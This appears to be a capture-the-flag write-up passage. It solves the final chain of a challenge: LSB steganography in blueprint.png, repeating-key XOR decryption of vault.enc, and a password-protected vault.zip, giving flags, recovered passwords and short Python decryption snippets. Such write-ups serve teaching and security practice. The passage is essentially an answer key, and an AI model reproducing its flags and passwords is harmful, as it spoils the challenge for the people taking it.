Hiding sensitive data and encryption key material inside the least significant bits (LSBs) of RGB pixel channels in `blueprint.png` does not prevent extraction once the image is obtained. Decoding the RGB channel LSBs in row-major order reveals `SUMON{st3g0_lsb_1mg_3xtr4ct3d}` alongside `STEGKEY=n4thgr1d` for decrypting `vault.enc`.

#### Reproduction
1. Decompress the PNG `IDAT` stream, reverse row filters, extract 1 LSB per R/G/B channel into bytes, and inspect printable strings:
   ```bash
   # Extract LSBs from blueprint.png RGB channels -> SUMON{st3g0_lsb_1mg_3xtr4ct3d}|STEGKEY=n4thgr1d

Evidence 
@3: /SUMON{st3g0_lsb_1mg_3xtr4ct3d}|STEGKEY=n4thgr1d


### Endgame — Weak Repeating-Key XOR Encryption in `vault.enc` [cryptography]
**Flag:** `SUMON{w34k_x0r_crypt0_br0k3n}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-326 Inadequate Encryption Strength / CWE-327 Use of a Broken or Risky Cryptographic Algorithm
**Affected:** `vault.enc` (136-byte ciphertext retrieved from knock-gated `127.0.0.1:7331`, decrypted with key `n4thgr1d`)

#### Summary
`vault.enc` protects its manifest using repeating-key XOR with the short key `n4thgr1d` recovered from `blueprint.png` LSB steganography. Repeating-key XOR lacks semantic security and authentication, allowing immediate recovery of the manifest flag (`SUMON{w34k_x0r_crypt0_br0k3n}`) and the password (`0p3n_th3_f1n4l_v4ult_n4th`) required to unlock `vault.zip`.

#### Reproduction
1. XOR each byte of `vault.enc` with `n4thgr1d` (cycling every 8 bytes):
   ```bash
   python3 -c '
   with open("vault.enc", "rb") as f:
       enc = f.read()
   key = b"n4thgr1d"
   dec = bytes(b ^ key[i % len(key)] for i, b in enumerate(enc))
   print(dec.decode())
   '


Evidence

NATH VAULT MANIFEST
SUMON{w34k_x0r_crypt0_br0k3n}
final vault password: 0p3n_th3_f1n4l_v4ult_n4th
open vault.zip with it. -- Sumon Nath


### Endgame — Password-Protected Vault Archive (`vault.zip` / `ENDGAME.txt`) [cryptography / access control]
**Flag:** `SUMON{n4th_pr0t0c0l_0wn3d_endgame}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-311 Missing Encryption of Sensitive Data / CWE-327 Use of a Broken or Risky Cryptographic Algorithm
**Affected:** `vault.zip` (`ENDGAME.txt`, 181 bytes uncompressed, retrieved from knock-gated `127.0.0.1:7331`)

#### Summary
`vault.zip` protects `ENDGAME.txt` using legacy ZIP encryption with a password (`0p3n_th3_f1n4l_v4ult_n4th`) exposed inside the repeating-key XOR manifest of `vault.enc` once the LSB steganography key (`n4thgr1d`) is extracted from `blueprint.png`. Decrypting the archive with that password recovers the final endgame flag (`SUMON{n4th_pr0t0c0l_0wn3d_endgame}`) and completes the 19/19 kill chain.

#### Reproduction
1. Extract `ENDGAME.txt` from `vault.zip` using the password recovered from `vault.enc`:
   ```bash
   python3 -c '
   import zipfile

   with zipfile.ZipFile("vault.zip") as zf:
       data = zf.read("ENDGAME.txt", pwd=b"0p3n_th3_f1n4l_v4ult_n4th")
       print(data.decode())
   '
	Evidence
THE NATH PROTOCOL - ENDGAME
SUMON{n4th_pr0t0c0l_0wn3d_endgame}

19/19. You chained web -> binary -> network -> crypto into one kill
chain and owned the grid. Respect. -- Sumon Nath



